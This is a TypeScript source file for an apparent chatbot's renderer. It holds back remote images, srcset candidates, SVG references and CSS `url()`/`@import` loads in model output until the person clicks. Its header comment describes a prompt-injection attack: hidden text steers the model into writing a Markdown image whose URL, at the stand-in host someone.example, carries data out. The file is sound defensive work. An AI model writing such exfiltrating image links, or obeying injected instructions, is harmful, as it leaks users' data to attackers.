import { hostOfAddress, isOwnAddressOf } from "@openbot/shared/web-address";
import { embedConfig } from "@/lib/embed/config";

/**
 * NOTHING A BOT WROTE LOADS FROM ANOTHER HOST UNTIL THE PERSON CLICKS.
 *
 * A Bot's words, its artifacts and the interfaces it draws are the model's output, and the model
 * reads whatever it was shown: a web page, an email, a file. Steered by words hidden in one of them,
 * it can write a picture whose address carries what it knows (`![](https://someone.example/x?d=…)`),
 * and a browser that draws the picture sends it there with no click. So, as Claude does (Rehberger,
 * 1 Aug 2023: a "Show Image" button, and nothing loads until it is pressed), a picture from another
 * host is drawn as a placeholder with a Show image button (components/web-image.tsx), and everything
 * else that would load from another host by itself is taken out: a `srcset`, a video's poster and
 * source, a track, an SVG `<image>`, `<use>` or `<feImage>`, a `background` attribute, and every
 * CSS `url()`, `image-set()` and `@import`, in a `style` attribute and in a `<style>`.
 *
 * OURS LOADS AT ONCE. This OpenBot's own address (the page's, and the server's when OpenBot is
 * embedded), a relative address, `data:` and `blob:` never leave this OpenBot, so a generated
 * picture, an attachment and an artifact's stored pictures draw as before.
 *
 * One rule for every surface: the reply's renderer (`rehypeHoldWebResources`, after the sanitizer
 * in `BotMarkdown`), an artifact's HTML and SVG (artifacts/kinds/sanitize.ts), a slide's picture and
 * the interface components a Bot draws (lib/copilot/a2ui-media.tsx) all ask `isOwnAddress`, which
 * reads shared/web-address.ts, the same rule OpenBot Mobile's replies keep (mobile/src/held-images.ts).
 */

const FALLBACK_BASE = "http://openbot.invalid/";

/** Where a relative address points: the page, or a stand-in outside a browser. */
function pageBase(): string {
  return typeof window === "undefined" ? FALLBACK_BASE : window.location.href;
}

/** The origins that are this OpenBot: the page's, and the server's when OpenBot is embedded. */
export function ownOrigins(): string[] {
  const origins = [new URL(pageBase()).origin];
  try {
    const api = embedConfig()?.apiBaseUrl;
    if (api) origins.push(new URL(api).origin);
  } catch {
    // A broken embed configuration names no server; the page's own origin still counts.
  }
  return origins;
}

/**
 * Whether loading `address` stays inside this OpenBot: a relative address, one on this OpenBot's
 * own origin, `data:`, `blob:` or `about:`. Anything else, a web address on another host, a
 * protocol-relative `//host/…`, a scheme the browser would hand elsewhere or an address that doesn't
 * parse, is not.
 */
export function isOwnAddress(
  address: string,
  origins: readonly string[] = ownOrigins(),
  base: string = pageBase(),
): boolean {
  return isOwnAddressOf(address, origins, base);
}

/** A web address on another host, as it would load: the one kind a click can show. */
export function isWebAddress(address: string): boolean {
  if (isOwnAddress(address)) return false;
  try {
    const url = new URL(address.trim(), pageBase());
    return url.protocol === "https:" || url.protocol === "http:";
  } catch {
    return false;
  }
}

/** The host a web address is on, for the placeholder to name, or nothing. */
export function hostOf(address: string): string | undefined {
  return hostOfAddress(address, pageBase());
}

/**
 * A `srcset` with only the candidates that stay inside this OpenBot, or nothing when none do. Each
 * candidate is an address and an optional width or density, separated by commas.
 */
export function ownSrcset(
  srcset: string,
  own: (address: string) => boolean = (address) => isOwnAddress(address),
): string | undefined {
  const kept: string[] = [];
  for (const { address, descriptors } of srcsetCandidates(srcset))
    if (own(address))
      kept.push(descriptors ? `${address} ${descriptors}` : address);
  return kept.length > 0 ? kept.join(", ") : undefined;
}

/**
 * A `srcset`'s candidates, read as the HTML standard reads them: an address runs to the next space
 * (a comma inside it, as in a `data:` address, is part of it; commas at its end close it), and its
 * descriptors run to the next comma.
 */
function srcsetCandidates(
  srcset: string,
): { address: string; descriptors: string }[] {
  const candidates: { address: string; descriptors: string }[] = [];
  let at = 0;
  const space = /[\t\n\f\r ]/;
  while (at < srcset.length) {
    while (
      at < srcset.length &&
      (space.test(srcset[at] ?? "") || srcset[at] === ",")
    )
      at += 1;
    if (at >= srcset.length) break;
    let end = at;
    while (end < srcset.length && !space.test(srcset[end] ?? "")) end += 1;
    let address = srcset.slice(at, end);
    at = end;
    let descriptors = "";
    if (/,+$/.test(address)) {
      address = address.replace(/,+$/, "");
    } else {
      let depth = 0;
      let stop = at;
      while (stop < srcset.length) {
        const char = srcset[stop];
        if (char === "(") depth += 1;
        else if (char === ")") depth = Math.max(0, depth - 1);
        else if (char === "," && depth === 0) break;
        stop += 1;
      }
      descriptors = srcset.slice(at, stop).trim();
      at = stop + 1;
    }
    if (address) candidates.push({ address, descriptors });
  }
  return candidates;
}

/** A CSS escape: up to six hex digits and one space after them, or any other one character. */
const CSS_ESCAPE = /\\(?:([0-9a-f]{1,6})[ \t\n\r\f]?|([^\n\r\f0-9a-f]))/gi;

/**
 * CSS with its escapes written out, so `\75 rl(` is read as the `url(` the browser reads, after the
 * step every browser starts with (CSS Syntax Level 3, "Preprocessing the input stream"): each line
 * break becomes one `\n`, and a null the character that stands for one. Every reading starts here.
 *
 * An escaped backslash stays escaped: written out alone it would start a new escape with the
 * characters after it, and the browser would read something this filter never saw.
 */
function unescapeCss(input: string): string {
  const css = input.replace(/\r\n?|\f/g, "\n").replaceAll("\0", "\ufffd");
  if (!css.includes("\\")) return css;
  return css.replace(CSS_ESCAPE, (_, hex: string | undefined, other) => {
    const char = hex === undefined ? (other as string) : fromCodePoint(hex);
    return char === "\\" ? "\\\\" : char;
  });
}

function fromCodePoint(hex: string): string {
  const code = Number.parseInt(hex, 16);
  return code === 0 || code > 0x10ffff || (code >= 0xd800 && code <= 0xdfff)
    ? "�"
    : String.fromCodePoint(code);
}

/** Functions that name a picture to load by a string inside them. */
const IMAGE_FUNCTIONS = new Set([
  "image-set",
  "-webkit-image-set",
  "image",
  "cross-fade",
  "-webkit-cross-fade",
  "src",
]);

/**
 * What else may be written inside a function that names a picture: a gradient, a colour, a number
 * and a picture's type. Nothing here can stand for an address. A function that isn't here (`var()`,
 * `env()`, `attr()`, `if()`, one CSS adds later) may be filled in by the browser with one, after
 * this filter has read it.
 */
const PICTURE_ARGUMENTS = new Set([
  "linear-gradient",
  "radial-gradient",
  "conic-gradient",
  "repeating-linear-gradient",
  "repeating-radial-gradient",
  "repeating-conic-gradient",
  "rgb",
  "rgba",
  "hsl",
  "hsla",
  "hwb",
  "lab",
  "lch",
  "oklab",
  "oklch",
  "color",
  "color-mix",
  "calc",
  "min",
  "max",
  "clamp",
  "light-dark",
  "type",
]);

/*
 * The filter reads CSS the way the browser's tokenizer does (CSS Syntax Level 3, "Tokenization"):
 * a string ends at its own quote or, broken, at a line break; a comment is not read; an unquoted
 * `url(` ends at its `)`, and a quote, a `(`, a control character or a space before more text makes
 * it a broken url, which runs on to the next `)`. A function is only a name at the start of a word.
 * Anything broken that would load is written out as `none`: it never loads, as the browser treats it,
 * and what comes after it is read on, as the browser reads on.
 */

const NEWLINE = /[\n\r\f]/;
const WHITESPACE = /[\t\n\r\f ]/;
/**
 * What a word goes on from, so a name after it is not a function's: a letter or a digit, or the `#`
 * or `@` that starts a name of its own.
 */
const NAME_BEFORE = /[a-z0-9_\-#@\u0080-\u{10ffff}\\]/iu;
/** A character that makes an unquoted `url(` broken: a quote, a `(` or a control character. */
function breaksUrl(char: string): boolean {
  if (char === '"' || char === "'" || char === "(") return true;
  const code = char.charCodeAt(0);
  return (
    code <= 0x08 ||
    code === 0x0b ||
    (code >= 0x0e && code <= 0x1f) ||
    code === 0x7f
  );
}

/**
 * The index just past the string whose quote is at `open`, whether a line break broke it, and
 * whether its own quote closed it.
 */
function stringEnd(
  css: string,
  open: number,
): { end: number; broken: boolean; closed: boolean } {
  const quote = css[open];
  for (let index = open + 1; index < css.length; index += 1) {
    const char = css[index] as string;
    if (char === quote) return { end: index + 1, broken: false, closed: true };
    if (char === "\\") index += 1;
    else if (NEWLINE.test(char))
      return { end: index, broken: true, closed: false };
  }
  return { end: css.length, broken: false, closed: false };
}

/** The index just past the comment that starts at `open`. */
function commentEnd(css: string, open: number): number {
  const close = css.indexOf("*/", open + 2);
  return close === -1 ? css.length : close + 2;
}

/** Where a function's arguments end, whether a `)` closed them, and whether any were broken. */
type Arguments = { end: number; broken: boolean; closed: boolean };

/**
 * The index just past the `)` that closes the function whose `(` is at `open` (or the end of the
 * text), and whether the browser reads anything in it as broken.
 */
function closing(css: string, open: number, fn: string): Arguments {
  let index = open + 1;
  if (fn === "url") {
    while (index < css.length && WHITESPACE.test(css[index] as string))
      index += 1;
    if (css[index] !== '"' && css[index] !== "'")
      return unquotedUrl(css, index);
  }
  let depth = 1;
  let broken = false;
  while (index < css.length) {
    const char = css[index];
    if (char === '"' || char === "'") {
      const string = stringEnd(css, index);
      broken ||= string.broken;
      index = string.end;
      continue;
    }
    if (char === "/" && css[index + 1] === "*") {
      index = commentEnd(css, index);
      continue;
    }
    if (char === "\\") index += 1;
    else if (char === "(") depth += 1;
    else if (char === ")") {
      depth -= 1;
      if (depth === 0) return { end: index + 1, broken, closed: true };
    }
    index += 1;
  }
  return { end: css.length, broken, closed: false };
}

/** An unquoted `url(`'s end, from its first character past the spaces, as the browser reads it. */
function unquotedUrl(css: string, from: number): Arguments {
  let broken = false;
  for (let index = from; index < css.length; index += 1) {
    const char = css[index] as string;
    if (char === ")") return { end: index + 1, broken, closed: true };
    if (broken) {
      if (char === "\\") index += 1;
      continue;
    }
    if (char === "\\") {
      if (NEWLINE.test(css[index + 1] ?? "")) broken = true;
      else index += 1;
    } else if (WHITESPACE.test(char)) {
      let next = index;
      while (next < css.length && WHITESPACE.test(css[next] as string))
        next += 1;
      if (next >= css.length || css[next] === ")") index = next - 1;
      else broken = true;
    } else if (breaksUrl(char)) broken = true;
  }
  return { end: css.length, broken, closed: false };
}

/**
 * An address as the browser reads it out of a string or a `url()`: an escaped line break is not
 * part of it, and an escaped backslash is one backslash (`unescapeCss` wrote out the rest).
 */
function addressIn(text: string): string {
  return text.replace(/\\(?:\r\n|[\n\r\f]|([\s\S]))/g, (_, char) => char ?? "");
}

/** Whether an address is a reference inside the document or our own. */
function isOurs(text: string, own: (address: string) => boolean): boolean {
  const address = addressIn(text);
  return address.startsWith("#") || (address !== "" && own(address));
}

/**
 * Whether what is inside a `url(…)` is ours: one string and nothing else, or an address without
 * quotes. Anything after the string (a comment, a modifier) or a string left open is not read as ours.
 */
function isOurUrl(inside: string, own: (address: string) => boolean): boolean {
  const target = inside.trim();
  if (target[0] !== '"' && target[0] !== "'") return isOurs(target, own);
  const { end, closed } = stringEnd(target, 0);
  return closed && end === target.length && isOurs(target.slice(1, -1), own);
}

/** A word, a number with its unit, or a colour's `#…`: nothing the browser fills in or loads. */
const PICTURE_WORD = /[#a-z0-9_.%+-]+/iy;

/**
 * Whether everything inside a function that names a picture is read as ours: each string and each
 * `url()` is a reference or our own address, and the rest is words, numbers and the functions in
 * `PICTURE_ARGUMENTS`. A list of what may be there, not of what may not, so anything the browser
 * could fill in later, or that this filter doesn't know, is not ours. Read once from start to end,
 * however deep the functions are nested.
 */
function hasOnlyOurPictures(
  css: string,
  own: (address: string) => boolean,
): boolean {
  let depth = 0;
  let index = 0;
  while (index < css.length) {
    const char = css[index] as string;
    if (char === '"' || char === "'") {
      const { end, closed } = stringEnd(css, index);
      if (!closed || !isOurs(css.slice(index + 1, end - 1), own)) return false;
      index = end;
      continue;
    }
    if (char === "/" && css[index + 1] === "*") {
      index = commentEnd(css, index);
      continue;
    }
    if (char === ")") {
      depth -= 1;
      if (depth < 0) return false;
      index += 1;
      continue;
    }
    if (WHITESPACE.test(char) || char === "," || char === "/" || char === "*") {
      index += 1;
      continue;
    }
    PICTURE_WORD.lastIndex = index;
    const word = PICTURE_WORD.exec(css)?.[0].toLowerCase();
    if (!word) return false;
    const open = index + word.length;
    if (css[open] !== "(") {
      index = open;
    } else if (word === "url") {
      // Always closed: the function around it is, and was read to its end past this one's.
      const { end, broken } = closing(css, open, word);
      if (broken || !isOurUrl(css.slice(open + 1, end - 1), own)) return false;
      index = end;
    } else if (IMAGE_FUNCTIONS.has(word) || PICTURE_ARGUMENTS.has(word)) {
      depth += 1;
      index = open + 1;
    } else return false;
  }
  return depth === 0;
}

/** What a taken-out picture is written as: a word of its own, whatever stands beside it. */
const NOTHING = " none ";

/*
 * THE LAST PASS. What the filter wrote is read once more, by a rule that knows no strings and no
 * comments: every `url()` and every function that names a picture, wherever it stands, must be ours.
 * So a place where the filter reads CSS otherwise than the browser does still leaves no address. Each
 * character is read a fixed number of times, however long the text or deep its functions.
 */

/** Any escape there still is reads as one character more here, as `unescapeCss` would write it out. */
function step(css: string, at: number): number {
  return css[at] === "\\" && css[at + 1] === "\\" ? 2 : 1;
}

/** The index of the quote that closes the string opened at `open`, line breaks and all, or -1. */
function quoteEnd(css: string, open: number): number {
  let index = open + 1;
  while (index < css.length) {
    if (css[index] === css[open]) return index;
    const next = index + step(css, index);
    index = css[index] === "\\" ? next + step(css, next) : next;
  }
  return -1;
}

/** The index of the `)` that closes the `(` at `open`, or -1. */
function parenEnd(css: string, open: number): number {
  let depth = 0;
  for (let index = open; index < css.length; index += 1) {
    const char = css[index];
    if (char === '"' || char === "'") {
      index = quoteEnd(css, index);
      if (index === -1) return -1;
    } else if (char === "(") depth += 1;
    else if (char === ")") {
      depth -= 1;
      if (depth === 0) return index;
    }
  }
  return -1;
}

const NAME_LETTER = /[a-z0-9-]/i;

/** The function whose `(` is at `open`, by the letters straight before it, and where they start. */
function functionAt(css: string, open: number): { fn: string; start: number } {
  let from = open;
  while (from > 0 && NAME_LETTER.test(css[from - 1] as string)) from -= 1;
  const word = css.slice(from, open);
  const first = word.search(/-?[a-z]/i);
  return first === -1
    ? { fn: "", start: open }
    : { fn: word.slice(first).toLowerCase(), start: from + first };
}

/** Whether an address is a reference or our own, its escapes read as `step` counts them. */
function isOurText(text: string, own: (address: string) => boolean): boolean {
  const address = text.replaceAll("\\\\", "\\");
  return address.startsWith("#") || own(address);
}

/** Whether what is inside a `url(…)`, its quotes and spaces taken off, is ours. */
function isOurTarget(
  inside: string,
  own: (address: string) => boolean,
): boolean {
  const trimmed = inside.trim();
  const target = /^(['"])([\s\S]*)\1$/.exec(trimmed)?.[2] ?? trimmed;
  return target !== "" && isOurText(target, own);
}

/** Whether every string and every `url()` between two places in a picture's function is ours. */
function namesOnlyOurs(
  css: string,
  from: number,
  to: number,
  own: (address: string) => boolean,
): boolean {
  // An escape in here would be read again at every level: nothing of ours is written with one.
  if (css.slice(from, to).includes("\\\\")) return false;
  let index = from;
  /** The end of the string being read, where a function that names a picture has no place. */
  let string = -1;
  while (index < to) {
    const char = css[index];
    if (index === string) string = -1;
    else if (string === -1 && (char === '"' || char === "'")) {
      string = quoteEnd(css, index);
      if (string === -1 || !isOurText(css.slice(index + 1, string), own))
        return false;
    } else if (char === "(") {
      const { fn } = functionAt(css, index);
      if (IMAGE_FUNCTIONS.has(fn) && string !== -1) return false;
      if (fn === "url") {
        const end = parenEnd(css, index);
        if (end === -1 || end >= (string === -1 ? to : string)) return false;
        const inside = css.slice(index + 1, end).trim();
        const quoted = /^['"]/.test(inside);
        if (
          quoted
            ? quoteEnd(inside, 0) !== inside.length - 1
            : /['"]/.test(inside)
        )
          return false;
        if (!isOurTarget(inside, own)) return false;
        index = end;
      }
    }
    index += 1;
  }
  return true;
}

/** How many functions, or strings, never closed are read past: each is read to the end of the text. */
const UNCLOSED = 16;

/** Whether the text after a function never closed names nothing that isn't ours, as its argument. */
function restIsOurs(
  rest: string,
  fn: string,
  own: (address: string) => boolean,
): boolean {
  if (fn === "url") return isOurTarget(rest, own);
  if (rest.includes("\\\\")) return false;
  let unclosed = 0;
  for (let index = 0; index < rest.length; index += 1) {
    if (rest[index] !== '"' && rest[index] !== "'") continue;
    const end = quoteEnd(rest, index);
    if (end === -1) {
      unclosed += 1;
      if (unclosed > UNCLOSED) return false;
    } else if (!isOurText(rest.slice(index + 1, end), own)) return false;
    else index = end;
  }
  return true;
}

/** The last pass: CSS as the filter wrote it, with anything not ours it still names taken out. */
function withoutAddressesLeft(
  written: string,
  own: (address: string) => boolean,
): string {
  const css = written.replace(/@import\b[^;]*;?/gi, " ");
  let out = "";
  let at = 0;
  let unclosed = 0;
  for (;;) {
    const open = css.indexOf("(", at);
    if (open === -1) return out + css.slice(at);
    const { fn, start } = functionAt(css, open);
    if (fn !== "url" && !IMAGE_FUNCTIONS.has(fn)) {
      out += css.slice(at, open + 1);
      at = open + 1;
      continue;
    }
    const end = parenEnd(css, open);
    if (end === -1) {
      // Never closed: the last address in the text, or the word in a string (`content:"url("`). All
      // the rest is inside it, and is read on. Too many, or one not ours, and the rest goes.
      unclosed += 1;
      if (unclosed > UNCLOSED || !restIsOurs(css.slice(open + 1), fn, own))
        return out + css.slice(at, start) + NOTHING;
      out += css.slice(at, open + 1);
      at = open + 1;
      continue;
    }
    const keep =
      fn === "url"
        ? isOurTarget(css.slice(open + 1, end), own)
        : namesOnlyOurs(css, open + 1, end, own);
    out += keep ? css.slice(at, end + 1) : css.slice(at, start) + NOTHING;
    at = end + 1;
  }
}

/** Whether CSS written out again (by the browser, say) names an address the last pass takes out. */
export function namesOutsideAddress(
  css: string,
  own: (address: string) => boolean = (address) => isOwnAddress(address),
): boolean {
  const read = unescapeCss(css);
  return withoutAddressesLeft(read, own) !== read;
}

/** How often CSS the last pass changed is read again before all of it goes. */
const PASSES = 4;

/**
 * CSS with nothing in it that loads from another host: `@import` is taken out, and a `url()` or an
 * `image-set()` (and the other functions that name a picture) becomes `none` unless all of it is
 * read as ours: a reference inside the same document (`url(#gradient)`), an address of this
 * OpenBot's own, and nothing the browser fills in later (`var()`). Read with its escapes written
 * out, token by token, and what that leaves is read once more (`withoutAddressesLeft`). When the
 * last pass takes something out, the rest is filtered again, since it may now read otherwise.
 */
export function cssWithoutOutsideLoads(
  input: string,
  own: (address: string) => boolean = (address) => isOwnAddress(address),
): string {
  let css = withoutOutsideTokens(input, own);
  for (let pass = 0; pass < PASSES; pass += 1) {
    const left = withoutAddressesLeft(css, own);
    if (left === css) return css;
    css = withoutOutsideTokens(left, own);
  }
  return "";
}

/** The filter's first reading, token by token (`cssWithoutOutsideLoads`). */
function withoutOutsideTokens(
  input: string,
  own: (address: string) => boolean,
): string {
  const css = unescapeCss(input).replace(/@import\b[^;]*;?/gi, "");
  let out = "";
  let at = 0;
  let index = 0;
  const name = /(-?[a-z][a-z0-9-]*)\(/iy;
  while (index < css.length) {
    const char = css[index] as string;
    if (char === '"' || char === "'") {
      index = stringEnd(css, index).end;
      continue;
    }
    if (char === "/" && css[index + 1] === "*") {
      index = commentEnd(css, index);
      continue;
    }
    if (char === "\\") {
      index += 2;
      continue;
    }
    name.lastIndex = index;
    const match =
      index > 0 && NAME_BEFORE.test(css[index - 1] as string)
        ? null
        : name.exec(css);
    if (!match) {
      index += 1;
      continue;
    }
    const fn = (match[1] ?? "").toLowerCase();
    const open = index + match[0].length - 1;
    if (fn !== "url" && !IMAGE_FUNCTIONS.has(fn)) {
      // Not one that loads: read on inside it, for a `url()` nested in a `var()` fallback and the like.
      index = open + 1;
      continue;
    }
    const { end, broken, closed } = closing(css, open, fn);
    const whole = css.slice(index, end);
    const inside = css.slice(open + 1, closed ? end - 1 : end);
    let keep: boolean;
    if (broken) keep = false;
    else if (fn === "url") keep = isOurUrl(inside, own);
    else keep = closed && hasOnlyOurPictures(inside, own);
    out += css.slice(at, index) + (keep ? whole : NOTHING);
    at = end;
    index = end;
  }
  return out + css.slice(at);
}

/** A transparent pixel: what an address held back in a diagram's source loads instead. */
export const BLANK_PICTURE =
  "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7";

/** A web address or a protocol-relative one, as written in a diagram's source. */
const ADDRESS_IN_TEXT = /(?:https?:)?\/\/[^\s"'()<>`|]+/gi;

/**
 * A Mermaid diagram's source with every address that would load from another host replaced by a
 * blank picture, and how many there were. Before Mermaid draws, not after: Mermaid lays a diagram
 * out in the live page, so a picture in it (an image shape, `A@{ img: "https://…" }`) or a style's
 * `url()` would load while it measured, before any sanitising of what it returns. A `click` line's
 * link is followed only on a click, and stays. `style`, `classDef` and `%%{init}%%` lines are read
 * as CSS too, escapes and all.
 */
export function mermaidWithoutOutsideLoads(
  source: string,
  own: (address: string) => boolean = (address) => isOwnAddress(address),
): { source: string; held: number } {
  let held = 0;
  const lines = source.split(/\r\n?|\n/).map((line) => {
    if (/^\s*click\b/i.test(line)) return line;
    let text = line;
    if (/^\s*(?:style|classDef|linkStyle)\b|%%\{/i.test(text)) {
      const clean = cssWithoutOutsideLoads(text, own);
      if (clean !== text) held += 1;
      text = clean;
    }
    return text.replace(ADDRESS_IN_TEXT, (address) => {
      if (own(address)) return address;
      held += 1;
      return BLANK_PICTURE;
    });
  });
  return { source: lines.join("\n"), held };
}

/** Whether CSS (or an SVG paint like `fill="url(…)"`) names anything that could load. */
const MAY_LOAD_CSS =
  /(?:url|image|image-set|cross-fade|src|@import)\s*\(|@import|\\/i;

/** The part of an HTML tree (hast) the plugin reads and changes. */
type HastNode = {
  type: string;
  tagName?: string;
  value?: string;
  properties?: Record<string, unknown>;
  children?: HastNode[];
};

/** Elements that load or run something of their own, which the sanitizer already removes. */
const NEVER_DRAWN = new Set([
  "script",
  "iframe",
  "frame",
  "frameset",
  "object",
  "embed",
  "applet",
  "link",
  "meta",
  "base",
  "portal",
]);

/** Properties (hast's names) that load the address they hold, on any element. */
const LOADS = [
  "src",
  "poster",
  "background",
  "data",
  "lowsrc",
  "dynsrc",
  "codeBase",
  "archive",
  "manifest",
  "icon",
] as const;

/** Properties that are text a person reads, never CSS. */
const WORDS = new Set([
  "alt",
  "title",
  "ariaLabel",
  "value",
  "label",
  "dataWebImage",
]);

/** The attribute a held picture's address moves to, so nothing loads it until it is asked for. */
export const HELD_IMAGE_ATTRIBUTE = "data-web-image";

/**
 * The element a held picture becomes in a Bot's Markdown, drawn by the `web-image` component as
 * Show image. Not an `img`, so a picture of OpenBot's own is still Streamdown's (its download
 * button, its "not available" line).
 */
export const HELD_IMAGE_TAG = "web-image";

/**
 * A rehype plugin: in a Bot's words, after the sanitizer, nothing loads from another host until the
 * person asks. A picture from another host keeps its place as a `<web-image>` with its address in
 * `data-web-image` (no `src`, so nothing fetches it), for the `web-image` component to draw as Show
 * image. Every other address that would load by itself is taken off, CSS included. See the top of
 * this file.
 *
 * NO OPTIONS. Streamdown keeps one processor per set of plugins, keyed by their options; this one
 * reads this OpenBot's own origin from the page each time it runs.
 */
export function rehypeHoldWebResources() {
  return (tree: HastNode) => {
    const origins = ownOrigins();
    const own = (address: string) => isOwnAddress(address, origins);
    const visit = (node: HastNode) => {
      if (node.children) {
        node.children = node.children.filter(
          (child) =>
            !(child.type === "element" && NEVER_DRAWN.has(child.tagName ?? "")),
        );
      }
      if (node.type === "element") {
        const tag = node.tagName ?? "";
        const properties = { ...(node.properties ?? {}) };
        if (tag === "img" && typeof properties.src === "string") {
          if (!own(properties.src)) {
            node.tagName = HELD_IMAGE_TAG;
            // hast's name for `data-web-image`.
            properties.dataWebImage = properties.src;
            delete properties.src;
            delete properties.srcSet;
          }
        }
        for (const key of LOADS) {
          const value = properties[key];
          if (typeof value === "string" && !own(value)) delete properties[key];
        }
        for (const key of ["srcSet", "imageSrcSet"]) {
          const value = properties[key];
          if (typeof value !== "string") continue;
          const kept = ownSrcset(value, own);
          if (kept === undefined) delete properties[key];
          else properties[key] = kept;
        }
        // A link is followed on a click; any other `href` (SVG's `<image>`, `<use>`) loads.
        if (tag !== "a" && tag !== "area") {
          for (const key of ["href", "xLinkHref"]) {
            const value = properties[key];
            if (
              typeof value === "string" &&
              !value.trim().startsWith("#") &&
              !own(value)
            )
              delete properties[key];
          }
        }
        for (const [key, value] of Object.entries(properties)) {
          if (WORDS.has(key) || typeof value !== "string") continue;
          if (MAY_LOAD_CSS.test(value))
            properties[key] = cssWithoutOutsideLoads(value, own);
        }
        node.properties = properties;
        if (tag === "style")
          for (const child of node.children ?? [])
            if (child.type === "text" && typeof child.value === "string")
              child.value = cssWithoutOutsideLoads(child.value, own);
      }
      for (const child of node.children ?? []) visit(child);
    };
    visit(tree);
  };
}
